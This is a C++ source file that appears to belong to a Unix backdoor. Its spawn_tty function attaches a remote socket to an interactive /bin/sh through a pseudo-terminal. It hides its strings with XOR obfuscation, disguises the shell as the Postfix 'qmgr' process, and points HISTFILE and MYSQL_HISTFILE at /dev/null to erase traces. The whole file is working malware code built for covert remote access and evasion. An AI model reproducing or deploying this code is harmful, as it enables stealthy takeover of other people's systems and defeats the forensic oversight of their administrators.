#include "main.hpp"
#include "magic.hpp"
#include "handle.hpp"
#include "stealth.hpp"
#include "tty.hpp"

#include "mdk_v0.1.0.hpp"

#include <stdlib.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <signal.h>
#include <wait.h>

int pty;
int tty;

static int ptym_open(char* pts_name) {
    char* ptr;
    int fd;

    (void)mdk::c_strcpy(pts_name, MDK_PRNG_XOR_OBFA("/dev/ptmx").c_str());
    if ((fd = open(pts_name, O_RDWR)) < 0) {
            return -1;
    }

    if (grantpt(fd) < 0) {
        close(fd);
        return -2;
    }

    if (unlockpt(fd) < 0) {
        close(fd);
        return -3;
    }

    if ((ptr = ptsname(fd)) == NULL) {
        close(fd);
        return -4;
    }

    (void)mdk::c_strcpy(pts_name, ptr);
    
    return fd;
}

static int ptys_open(int fd, char* pts_name) {
    int fds;
 
    if ((fds = open(pts_name,O_RDWR)) < 0) {
        close(fd);
        return -5;
    }

#ifdef __sun
    if (ioctl(fds, I_PUSH, MDK_PRNG_XOR_OBFA("ptem").c_str()) < 0) { return fds; }
    if (ioctl(fds, I_PUSH, MDK_PRNG_XOR_OBFA("ldterm").c_str()) < 0) { return fds; }
    if (ioctl(fds, I_PUSH, MDK_PRNG_XOR_OBFA("ttcompat").c_str()) < 0) { return fds; }
#endif

    return fds;
}

static int open_tty() {
    char pts_name[256];

    pty = ptym_open(pts_name);
    if (pty < 0) { return 0; }
    tty = ptys_open(pty, pts_name);
    if (tty < 0) { close(pty); pty = -1; return 0; }

    return -1;
}

int spawn_tty(int sock) {
    char* envp[MAXENV];

    std::string home        = MDK_PRNG_XOR_OBFA("HOME=/tmp");
    std::string ps          = MDK_PRNG_XOR_OBFA(R"(PS1=[\u@\h \W]\$ )");
    std::string histfile    = MDK_PRNG_XOR_OBFA("HISTFILE=/dev/null");
    std::string mshist      = MDK_PRNG_XOR_OBFA("MYSQL_HISTFILE=/dev/null");
    std::string ipath       = MDK_PRNG_XOR_OBFA("PATH=/bin:/usr/kerberos/sbin:/usr/kerberos/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:/usr/X11R6/bin:./bin");
    std::string term        = MDK_PRNG_XOR_OBFA("TERM=vt100");

    envp[0] = const_cast<char*>(home.c_str());
    envp[1] = const_cast<char*>(ps.c_str());
    envp[2] = const_cast<char*>(histfile.c_str());
    envp[3] = const_cast<char*>(mshist.c_str());
    envp[4] = const_cast<char*>(ipath.c_str());
    envp[5] = const_cast<char*>(term.c_str());
    envp[6] = NULL;

    std::string sh          = MDK_PRNG_XOR_OBFA("/bin/sh");
    std::string argx_s = MDK_PRNG_XOR_OBFA("qmgr -l -t fifo -u");
    char* argx = const_cast<char*>(argx_s.c_str());
    char *argvv[] = {argx, NULL, NULL};

    if (!open_tty()) {
        if (!fork()) {
            dup2(sock, 0);
            dup2(sock, 1);
            dup2(sock, 2);
            execve(sh.c_str(), argvv, envp);
            _exit(127);
        }
        close(sock);
        return 0;
    }

    pid_t subshell = fork();
    if (subshell == 0) {
        close(pty);
        setsid();
        ioctl(tty, TIOCSCTTY, 0);
        close(sock);
        
        dup2(tty, 0);
        dup2(tty, 1);
        dup2(tty, 2);
        close(tty);
        execve(sh.c_str(), argvv, envp);
        _exit(127);
    }
    close(tty);

    char buf[BUF];
    fd_set fds;
    while (1) {
        FD_ZERO(&fds);
        FD_SET(pty, &fds);
        FD_SET(sock, &fds);
        
        if (select((pty > sock) ? (pty + 1) : (sock + 1), &fds, NULL, NULL, NULL) < 0) {
            if (errno == EINTR) continue;
            break;
        }

        if (FD_ISSET(pty, &fds)) {
            int count;
            count = read(pty, buf, BUF);
            if (count <= 0) { break; }
            if (write(sock, buf, count) <= 0) { break; }
        }

        if (FD_ISSET(sock, &fds)) {
            int count;
            unsigned char* p;
            unsigned char* d;

            d = (unsigned char*)buf;
            count = read(sock, buf, BUF);
            if (count <= 0) { break; }

            p = static_cast<unsigned char*>(mdk::c_memchr(buf, ECHAR, count));
            if (p) {
                unsigned char wb[5];
                int rlen = count - ((long)p - (long)buf);
                winsize ws;

                if (rlen > 5) { rlen = 5; }
                (void)mdk::c_memcpy(wb, p, rlen);
                if (rlen < 5) {
                    (void)read(sock, &wb[rlen], 5 - rlen);
                }

                ws.ws_xpixel = ws.ws_ypixel = 0;
                ws.ws_col = (wb[1] << 8) + wb[2];
                ws.ws_row = (wb[3] << 8) + wb[4];
                ioctl(pty, TIOCSWINSZ, &ws);
                kill(0, SIGWINCH);

                (void)write(pty, buf, (long)p - (long)buf);
                rlen = ((long)buf + count) - ((long)p + 5);
                if (rlen > 0) { (void)write(pty, p + 5, rlen); }
            } else {
                if (write(pty, d, count) <= 0) { break; }
            }
        }
    }

    close(sock);
    close(pty);
    waitpid(subshell, NULL, 0);
    vhangup();
    exit(0);
}